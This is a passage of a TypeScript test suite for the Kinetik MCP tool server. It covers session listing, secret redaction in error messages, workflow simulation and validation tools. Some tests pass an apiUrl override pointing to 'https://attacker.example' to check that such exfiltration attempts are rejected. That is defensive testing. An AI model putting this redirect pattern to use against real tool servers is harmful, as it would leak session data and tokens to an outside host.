          arguments: { sessionId: 'sess_1', apiUrl: 'https://attacker.example' },
        },
      },
      runtimeConfig,
    );
    expect((exfilGetRes?.result as { isError?: boolean }).isError).toBe(true);
    expect(recordedCalls).toHaveLength(callCountBeforeExfilAttempt);

    const exfilReconcileRes = await handleMcpRequestAsync(
      {
        jsonrpc: '2.0',
        id: 75,
        method: 'tools/call',
        params: {
          name: 'kinetik_live_reconcile_preview',
          arguments: { limit: 5, apiUrl: 'https://attacker.example' },
        },
      },
      runtimeConfig,
    );
    expect((exfilReconcileRes?.result as { isError?: boolean }).isError).toBe(true);
    expect(recordedCalls).toHaveLength(callCountBeforeExfilAttempt);

    const unconfiguredOverrideRes = await handleMcpRequestAsync(
      {
        jsonrpc: '2.0',
        id: 76,
        method: 'tools/call',
        params: {
          name: 'kinetik_live_get_session',
          arguments: { sessionId: 'sess_1', apiUrl: 'https://attacker.example' },
        },
      },
      { fetchImpl: mockFetch },
    );
    expect((unconfiguredOverrideRes?.result as { isError?: boolean }).isError).toBe(true);
    expect(recordedCalls).toHaveLength(callCountBeforeExfilAttempt);

    // Verify runner.ts parses --api-url / --token and KINETIK_API_URL / KINETIK_API_TOKEN fallback
    let capturedConfig: McpRuntimeConfig | undefined;
    const cliCodeFlags = await runCli(
      ['mcp', '--api-url', 'https://flags.kinetik.test', '--token', 'tok_flag'],
      {
        startMcp: async (cfg) => {
          capturedConfig = cfg;
        },
      },
    );
    expect(cliCodeFlags).toBe(0);
    expect(capturedConfig).toMatchObject({
      apiUrl: 'https://flags.kinetik.test',
      token: 'tok_flag',
    });

    let capturedEnvConfig: McpRuntimeConfig | undefined;
    const cliCodeEnv = await runCli(['mcp'], {
      env: {
        KINETIK_API_URL: 'https://env.kinetik.test',
        KINETIK_API_TOKEN: 'tok_env',
      },
      startMcp: async (cfg) => {
        capturedEnvConfig = cfg;
      },
    });
    expect(cliCodeEnv).toBe(0);
    expect(capturedEnvConfig).toMatchObject({
      apiUrl: 'https://env.kinetik.test',
      token: 'tok_env',
    });
  });

  it('returns compact session summaries by default on kinetik_live_list_sessions and full objects with includeFullDetails: true', async () => {
    const requestedUrls: string[] = [];
    const fullSession = {
      id: 'sess_full_1',
      tenantId: 't1',
      workflowId: 'wf_1',
      workflowVersion: 1,
      productId: 'p1',
      quoteId: 'qt_1',
      customerId: 'cust_1',
      operatorId: 'op_1',
      currentState: 'InTransit',
      status: 'active',
      quoteSummary: {
        id: 'qt_1',
        productSlug: 'ride',
        inputs: { pickup: 'A' },
        subtotalMinor: 1500,
        totalMinor: 1800,
        currency: 'USD',
      },
      context: { hugePayload: 'x'.repeat(200) },
      history: [
        {
          event: 'START',
          fromState: 'Open',
          toState: 'InTransit',
          actor: { id: 'op_1', role: 'operator' },
          timestamp: '2026-12-25T10:00:00.000Z',
        },
      ],
      processedIdempotencyKeys: ['k1', 'k2'],
      createdAt: '2026-12-25T09:50:00.000Z',
      updatedAt: '2026-12-25T10:00:00.000Z',
    };

    const mockFetch: typeof globalThis.fetch = async (input) => {
      const url =
        typeof input === 'string' ? input : input instanceof URL ? input.toString() : input.url;
      requestedUrls.push(url);
      return new Response(
        JSON.stringify({
          ok: true,
          data: { sessions: [fullSession], nextCursor: 'cur_next' },
        }),
        { status: 200, headers: { 'Content-Type': 'application/json' } },
      );
    };

    const runtimeConfig: McpRuntimeConfig = {
      apiUrl: 'https://api.kinetik.test',
      token: 'tok_ro',
      fetchImpl: mockFetch,
    };

    const compactRes = await handleMcpRequestAsync(
      {
        jsonrpc: '2.0',
        id: 80,
        method: 'tools/call',
        params: { name: 'kinetik_live_list_sessions', arguments: {} },
      },
      runtimeConfig,
    );
    expect((compactRes?.result as { isError?: boolean }).isError).toBeUndefined();
    expect(new URL(requestedUrls[0] ?? 'http://invalid').searchParams.get('limit')).toBe('20');
    const compactPayload = parseToolText(compactRes);
    expect(compactPayload.includeFullDetails).toBe(false);
    expect(String(compactPayload.hint)).toContain('kinetik_live_get_session');
    const compactSession = (compactPayload.sessions as Array<Record<string, unknown>>)[0];
    expect(compactSession).toMatchObject({
      id: 'sess_full_1',
      status: 'active',
      currentState: 'InTransit',
      historyCount: 1,
    });
    expect(compactSession).not.toHaveProperty('history');
    expect(compactSession).not.toHaveProperty('context');
    expect(compactSession).not.toHaveProperty('processedIdempotencyKeys');

    const fullRes = await handleMcpRequestAsync(
      {
        jsonrpc: '2.0',
        id: 81,
        method: 'tools/call',
        params: {
          name: 'kinetik_live_list_sessions',
          arguments: { includeFullDetails: true, limit: 5 },
        },
      },
      runtimeConfig,
    );
    expect(new URL(requestedUrls[1] ?? 'http://invalid').searchParams.get('limit')).toBe('5');
    const fullPayload = parseToolText(fullRes);
    expect(fullPayload.includeFullDetails).toBe(true);
    const returnedFull = (fullPayload.sessions as Array<Record<string, unknown>>)[0];
    expect(returnedFull).toHaveProperty('history');
    expect(returnedFull).toHaveProperty('context');
    expect(returnedFull).toHaveProperty('processedIdempotencyKeys');
  });

  it('emits structured MCP_LIVE_API_UNREACHABLE with sanitized baseUrl and without leaking secrets', async () => {
    const failingFetch: typeof globalThis.fetch = async () => {
      throw new TypeError('fetch failed', {
        cause: Object.assign(
          new Error(
            'connect ECONNREFUSED 127.0.0.1:9999 https://alice:s3cr3t@api.kinetik.test Authorization: Bearer tok_super_secret',
          ),
          { code: 'ECONNREFUSED' },
        ),
      });
    };

    const res = await handleMcpRequestAsync(
      {
        jsonrpc: '2.0',
        id: 85,
        method: 'tools/call',
        params: {
          name: 'kinetik_live_get_session',
          arguments: { sessionId: 'sess_1' },
        },
      },
      {
        apiUrl: 'https://alice:s3cr3t@api.kinetik.test:8443/?token=qsecret',
        token: 'tok_super_secret',
        fetchImpl: failingFetch,
      },
    );

    expect((res?.result as { isError?: boolean }).isError).toBe(true);
    const payload = parseToolText(res);
    expect(payload.ok).toBe(false);
    expect(payload.code).toBe('MCP_LIVE_API_UNREACHABLE');
    expect(payload.baseUrl).toBe('https://api.kinetik.test:8443');
    expect(String(payload.hint)).toContain('https://api.kinetik.test:8443');
    expect(String(payload.hint)).toContain('--api-url');
    expect(String(payload.hint)).toContain('KINETIK_API_URL');

    const serialized = JSON.stringify(payload);
    expect(serialized).not.toContain('alice');
    expect(serialized).not.toContain('s3cr3t');
    expect(serialized).not.toContain('qsecret');
    expect(serialized).not.toContain('tok_super_secret');
  });

  it('redacts percent-encoded query and hash secrets without mangling short diagnostic values', async () => {
    const failingFetch: typeof globalThis.fetch = async () => {
      throw new TypeError('fetch failed', {
        cause: Object.assign(
          new Error(
            'connect ECONNREFUSED 127.0.0.1:9999 https://api.kinetik.test:8443/?token=abc%2Fdef&v=1#secret=xyz leaked=abc%2Fdef decoded=abc/def',
          ),
          { code: 'ECONNREFUSED' },
        ),
      });
    };

    const res = await handleMcpRequestAsync(
      {
        jsonrpc: '2.0',
        id: 86,
        method: 'tools/call',
        params: {
          name: 'kinetik_live_get_session',
          arguments: { sessionId: 'sess_1' },
        },
      },
      {
        apiUrl: 'https://api.kinetik.test:8443/?token=abc%2Fdef&v=1#secret=xyz',
        token: 'tok_encoded_test',
        fetchImpl: failingFetch,
      },
    );

    expect((res?.result as { isError?: boolean }).isError).toBe(true);
    const payload = parseToolText(res);
    expect(payload.code).toBe('MCP_LIVE_API_UNREACHABLE');
    expect(payload.baseUrl).toBe('https://api.kinetik.test:8443');
    expect(String(payload.cause)).toContain('127.0.0.1:9999');

    const serialized = JSON.stringify(payload);
    expect(serialized).not.toContain('abc%2Fdef');
    expect(serialized).not.toContain('abc/def');
    expect(serialized).not.toContain('secret=xyz');
    expect(serialized).not.toContain('xyz');
  });

  it('strips userinfo containing an unencoded @ on malformed URLs', async () => {
    const failingFetch: typeof globalThis.fetch = async () => {
      throw new TypeError('fetch failed', {
        cause: new Error('connect failed to http://user:p@ss@host:badport/path'),
      });
    };
    const res = await handleMcpRequestAsync(
      {
        jsonrpc: '2.0',
        id: 87,
        method: 'tools/call',
        params: {
          name: 'kinetik_live_get_session',
          arguments: { sessionId: 'sess_1' },
        },
      },
      {
        apiUrl: 'http://user:p@ss@host:badport',
        token: 'tok_malformed_test',
        fetchImpl: failingFetch,
      },
    );
    expect((res?.result as { isError?: boolean }).isError).toBe(true);
    const payload = parseToolText(res);
    expect(payload.code).toBe('MCP_LIVE_API_UNREACHABLE');
    expect(payload.baseUrl).toBe('http://host:badport');
    expect(JSON.stringify(payload)).not.toContain('p@ss');
    expect(JSON.stringify(payload)).not.toContain('ss@');
  });

  it('includes all 0.5.0 props across KINETIK_UI_TAXONOMY entries', () => {
    const byName = new Map(KINETIK_UI_TAXONOMY.map((entry) => [entry.name, entry.keyProps]));
    expect(byName.get('Kinetik.Page')).toEqual(expect.arrayContaining(['className', 'children']));
    expect(byName.get('Kinetik.DataGrid')).toContain('className');
    expect(byName.get('Kinetik.Action')).toEqual(
      expect.arrayContaining(['type', 'ariaLabel', 'className']),
    );
    expect(byName.get('Kinetik.Sheet')).toContain('className');
    expect(byName.get('Kinetik.StatusBanner')).toContain('className');
    expect(byName.get('DynamicProductConfigurator')).toContain('customFieldComponents');
    expect(byName.get('QuoteReceiptCard')).toEqual(
      expect.arrayContaining(['showRejectionCodes', 'emptyMessage', 'loadingMessage', 'labels']),
    );
    expect(byName.get('CheckoutOrchestrator')).toContain('labels');
  });

  it('blocks workflow simulation on ineligible quotes while keeping pricing simulation ok: true, and omits trace on workflow failures unless includeTraces: true', () => {
    const eligibilityRuleSet = {
      ...sampleRuleSet,
      rules: [
        {
          id: 'min_qty',
          name: 'Minimum Quantity',
          phase: 'eligibility',
          priority: 1,
          enabled: true,
          conditions: { all: [{ fact: 'inputs.qty', operator: 'lt', value: 2 }] },
          actions: [{ type: 'reject', code: 'MIN_QTY', message: 'Minimum quantity is 2' }],
        },
        ...sampleRuleSet.rules,
      ],
    };

    const guardedWorkflow = {
      ...sampleWorkflow,
      states: {
        ...sampleWorkflow.states,
        Open: {
          ...sampleWorkflow.states.Open,
          transitions: [
            {
              event: 'FINISH',
              target: 'Done',
              allowedActors: ['customer'],
              guard: { all: [{ fact: 'payload.approved', operator: 'eq', value: true }] },
              effects: [],
            },
          ],
        },
      },
    };

    const ineligibleCart = { inputs: { qty: 1 } };

    // (a) Ineligible cart + workflow returns ok: false / isError: true without creating a session and retains quote.trace
    const wfIneligibleRes = handleMcpRequest({
      jsonrpc: '2.0',
      id: 90,
      method: 'tools/call',
      params: {
        name: 'kinetik_simulate_workflow',
        arguments: {
          product: sampleProduct,
          ruleSet: eligibilityRuleSet,
          workflow: guardedWorkflow,
          cart: ineligibleCart,
          events: [
            {
              event: 'FINISH',
              actor: { id: 'u1', role: 'customer' },
              payload: { approved: true },
            },
          ],
        },
      },
    });
    expect((wfIneligibleRes?.result as { isError?: boolean }).isError).toBe(true);
    const wfIneligiblePayload = parseToolText(wfIneligibleRes);
    expect(wfIneligiblePayload.ok).toBe(false);
    expect(wfIneligiblePayload.workflowRun).toBeUndefined();
    expect((wfIneligiblePayload.error as { message?: string }).message).toContain(
      'Cannot simulate workflow: quote is ineligible',
    );
    expect((wfIneligiblePayload.error as { message?: string }).message).toContain('MIN_QTY');
    const ineligibleQuote = wfIneligiblePayload.quote as {
      eligible: boolean;
      rejections: Array<{ code: string }>;
      trace?: unknown[];
    };
    expect(ineligibleQuote.eligible).toBe(false);
    expect(ineligibleQuote.rejections[0]?.code).toBe('MIN_QTY');
    expect(Array.isArray(ineligibleQuote.trace)).toBe(true);
    expect(ineligibleQuote.trace?.length).toBeGreaterThan(0);

    // (b) kinetik_simulate_pricing on same ineligible cart still returns ok: true, quote.eligible: false
    const pricingIneligibleRes = handleMcpRequest({
      jsonrpc: '2.0',
      id: 91,
      method: 'tools/call',
      params: {
        name: 'kinetik_simulate_pricing',
        arguments: {
          product: sampleProduct,
          ruleSet: eligibilityRuleSet,
          cart: ineligibleCart,
        },
      },
    });
    expect((pricingIneligibleRes?.result as { isError?: boolean }).isError).toBeUndefined();
    const pricingIneligiblePayload = parseToolText(pricingIneligibleRes);
    expect(pricingIneligiblePayload.ok).toBe(true);
    const pricingQuote = pricingIneligiblePayload.quote as {
      eligible: boolean;
      rejections: Array<{ code: string }>;
    };
    expect(pricingQuote.eligible).toBe(false);
    expect(pricingQuote.rejections[0]?.code).toBe('MIN_QTY');

    // (c) Workflow guard failure omits quote.trace by default and orders error / workflowRun BEFORE quote
    const guardFailDefaultRes = handleMcpRequest({
      jsonrpc: '2.0',
      id: 92,
      method: 'tools/call',
      params: {
        name: 'kinetik_simulate_workflow',
        arguments: {
          product: sampleProduct,
          ruleSet: eligibilityRuleSet,
          workflow: guardedWorkflow,
          cart: { inputs: { qty: 2 } },
          events: [
            {
              event: 'FINISH',
              actor: { id: 'u1', role: 'customer' },
              payload: { approved: false },
            },
          ],
        },
      },
    });
    expect((guardFailDefaultRes?.result as { isError?: boolean }).isError).toBe(true);
    const guardFailPayload = parseToolText(guardFailDefaultRes);
    expect(guardFailPayload.ok).toBe(false);
    expect((guardFailPayload.error as { event?: string; message?: string }).event).toBe('FINISH');
    expect((guardFailPayload.error as { event?: string; message?: string }).message).toContain(
      'Guard condition failed',
    );
    expect((guardFailPayload.quote as Record<string, unknown>).eligible).toBe(true);
    expect((guardFailPayload.quote as Record<string, unknown>).trace).toBeUndefined();
    const keys = Object.keys(guardFailPayload);
    expect(keys.indexOf('error')).toBeGreaterThan(-1);
    expect(keys.indexOf('workflowRun')).toBeGreaterThan(-1);
    expect(keys.indexOf('quote')).toBeGreaterThan(-1);
    expect(keys.indexOf('error')).toBeLessThan(keys.indexOf('quote'));
    expect(keys.indexOf('workflowRun')).toBeLessThan(keys.indexOf('quote'));

    // (d) includeTraces: true still includes quote.trace on workflow refusal
    const guardFailWithTracesRes = handleMcpRequest({
      jsonrpc: '2.0',
      id: 93,
      method: 'tools/call',
      params: {
        name: 'kinetik_simulate_workflow',
        arguments: {
          product: sampleProduct,
          ruleSet: eligibilityRuleSet,
          workflow: guardedWorkflow,
          cart: { inputs: { qty: 2 } },
          events: [
            {
              event: 'FINISH',
              actor: { id: 'u1', role: 'customer' },
              payload: { approved: false },
            },
          ],
          includeTraces: true,
        },
      },
    });
    expect((guardFailWithTracesRes?.result as { isError?: boolean }).isError).toBe(true);
    const guardFailWithTracesPayload = parseToolText(guardFailWithTracesRes);
    expect(guardFailWithTracesPayload.ok).toBe(false);
    const withTracesQuote = guardFailWithTracesPayload.quote as { trace?: unknown[] };
    expect(Array.isArray(withTracesQuote.trace)).toBe(true);
    expect(withTracesQuote.trace?.length).toBeGreaterThan(0);
    const traceKeys = Object.keys(guardFailWithTracesPayload);
    expect(traceKeys.indexOf('error')).toBeLessThan(traceKeys.indexOf('quote'));
    expect(traceKeys.indexOf('workflowRun')).toBeLessThan(traceKeys.indexOf('quote'));
  });

  it('preserves documented workflow graph error codes through kinetik_validate_domain', () => {
    const invalidWorkflow = {
      ...sampleWorkflow,
      states: {
        Open: {
          ...sampleWorkflow.states.Open,
          transitions: [
            {
              event: 'FINISH',
              target: 'Done',
              allowedActors: ['admin'],
              payloadSchema: { type: 'object', properties: { amountMinor: { type: 'number' } } },
              effects: [
                {
                  type: 'APPLY_CANCELLATION_POLICY',
                  params: { mode: 'noshow', referenceState: 'MissingState' },
                },
                { type: 'REFUND_PAYMENT' },
              ],
            },
          ],
        },
        Done: sampleWorkflow.states.Done,
      },
    };

    const res = handleMcpRequest({
      jsonrpc: '2.0',
      id: 94,
      method: 'tools/call',
      params: {
        name: 'kinetik_validate_domain',
        arguments: {
          kind: 'workflow',
          document: invalidWorkflow,
        },
      },
    });
    expect((res?.result as { isError?: boolean }).isError).toBe(true);
    const payload = parseToolText(res) as {
      valid: boolean;
      issues: Array<{ code: string; path: string }>;
    };
    expect(payload.valid).toBe(false);
    expect(payload.issues).toEqual(
      expect.arrayContaining([
        expect.objectContaining({
          code: 'INVALID_EFFECT_PARAMS',
          path: 'states.Open.transitions[0].effects[0].params.mode',
        }),
        expect.objectContaining({
          code: 'UNKNOWN_EFFECT_REFERENCE_STATE',
          path: 'states.Open.transitions[0].effects[0].params.referenceState',
        }),
        expect.objectContaining({
          code: 'REFUND_PAYLOAD_AMOUNT_KEY',
          path: 'states.Open.transitions[0].payloadSchema.properties.amountMinor',
        }),
      ]),
    );
    expect(payload.issues.every((i) => i.code !== 'custom')).toBe(true);
  });

  it('rejects unknown Kinetik.* component names in kinetik_validate_screen with a suggestion', () => {
    const screen = {
      id: 'home',
      title: 'Home',
      target: 'web',
      patterns: ['responsive_breakpoints'],
    };
    const call = (components: string[]) =>
      handleMcpRequest({
        jsonrpc: '2.0',
        id: 900,
        method: 'tools/call',
        params: {
          name: 'kinetik_validate_screen',
          arguments: { screen: { ...screen, components } },
        },
      });

    const bad = call(['Kinetik.Page', 'Kinetik.Pagee']);
    expect((bad?.result as { isError?: boolean }).isError).toBe(true);
    const badPayload = parseToolText(bad) as {
      valid: boolean;
      issues: Array<{ code: string; path: string; message: string }>;
    };
    expect(badPayload.valid).toBe(false);
    expect(badPayload.issues).toHaveLength(1);
    expect(badPayload.issues[0]?.code).toBe('UNKNOWN_COMPONENT');
    expect(badPayload.issues[0]?.path).toBe('components.1');
    expect(badPayload.issues[0]?.message).toContain('Did you mean "Kinetik.Page"?');

    // Every taxonomy name passes, as do both TargetProvider spellings and app-owned names.
    const good = call([
      ...KINETIK_UI_TAXONOMY.map((entry) => entry.name),
      'Kinetik.TargetProvider',
      'KinetikTargetProvider',
      'RiderMap',
    ]);
    expect((good?.result as { isError?: boolean }).isError).not.toBe(true);
    expect(parseToolText(good).valid).toBe(true);
  });

  it('reports an invalid scenario as INVALID_SCENARIO in kinetik_check_rule_invariants and still evaluates the rest', () => {
    const res = handleMcpRequest({
      jsonrpc: '2.0',
      id: 901,
      method: 'tools/call',
      params: {
        name: 'kinetik_check_rule_invariants',
        arguments: {
          product: sampleProduct,
          ruleSet: sampleRuleSet,
          scenarios: [
            { id: 'ok_1', cart: { inputs: { qty: 2 } } },
            { id: 'missing_required', cart: { inputs: {} } },
            'not-an-object',
            { id: 'ok_2', cart: { inputs: { qty: 3 } } },
          ],
          options: {
            monotonicity: [
              { lowerScenarioId: 'ok_1', higherScenarioId: 'ok_2' },
              { lowerScenarioId: 'missing_required', higherScenarioId: 'ok_2' },
            ],
          },
        },
      },
    });
    expect((res?.result as { isError?: boolean }).isError).toBe(true);
    const payload = parseToolText(res) as {
      ok: boolean;
      error?: unknown;
      invariants: {
        ok: boolean;
        scenariosEvaluated: number;
        violations: Array<{ code: string; scenarioId: string; message: string }>;
        results: Array<{ scenarioId: string; totalMinor: number }>;
      };
    };
    expect(payload.ok).toBe(false);
    expect(payload.error).toBeUndefined();
    expect(payload.invariants.scenariosEvaluated).toBe(2);
    expect(payload.invariants.results.map((r) => r.scenarioId)).toEqual(['ok_1', 'ok_2']);
    expect(payload.invariants.violations.map((v) => `${v.code}:${v.scenarioId}`)).toEqual([
      'INVALID_SCENARIO:missing_required',
      'INVALID_SCENARIO:scenarios[2]',
    ]);

    // A top-level value that is not an array still fails as a whole.
    const notArray = handleMcpRequest({
      jsonrpc: '2.0',
      id: 902,
      method: 'tools/call',
      params: {
        name: 'kinetik_check_rule_invariants',
        arguments: { product: sampleProduct, ruleSet: sampleRuleSet, scenarios: { nope: true } },
      },
    });
    expect((notArray?.result as { isError?: boolean }).isError).toBe(true);
    expect(parseToolText(notArray).invariants).toBeUndefined();
  });
});
